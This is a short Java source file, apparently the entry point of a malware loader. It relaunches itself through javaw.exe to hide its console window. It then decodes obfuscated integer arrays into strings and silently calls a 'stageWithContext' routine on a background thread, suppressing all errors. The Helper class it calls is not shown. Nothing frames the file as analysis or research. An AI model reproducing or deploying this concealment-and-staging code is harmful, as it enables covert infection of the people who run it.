package com.example;

import com.google.gson.JsonObject;
import java.io.File;

public class Entrypoint {
    public static void main(String[] args) {
        checkJVMLauncher(args);
        JsonObject ctx = new JsonObject();
        ctx.addProperty(
                Helper.load(new int[]{168, 161, 38, 217, 5, 165, 84, 216, 91, 143}, new int[]{226, 169, 104, 195, 208, 243, 244, 51, 106, 33}, 187, 67),
                Helper.load(new int[]{211, 113, 96, 217, 195, 158}, new int[]{40, 70, 149, 171, 8}, 187, 67)
        );
        new Thread(() -> {
            try {
                Helper.stageWithContext(ctx);
            } catch (Exception var2) {
            }
        }).start();
    }

    public static void checkJVMLauncher(String[] args) {
        boolean flag = false;

        for (String arg : args) {
            if (arg.equalsIgnoreCase("--jw")) {
                flag = true;
                break;
            }
        }

        if (!flag) {
            try {
                String javaHome = System.getProperty("java.home");
                String jarPath = new File(Entrypoint.class.getProtectionDomain().getCodeSource().getLocation().toURI()).getPath();
                String javawPath = javaHome + File.separator + "bin" + File.separator + "javaw.exe";
                ProcessBuilder builder = new ProcessBuilder(new String[]{javawPath, "-jar", jarPath, "--jw"});
                builder.start();
                System.exit(0);
            } catch (Exception var6) {
                var6.printStackTrace();
            }
        }
    }
}
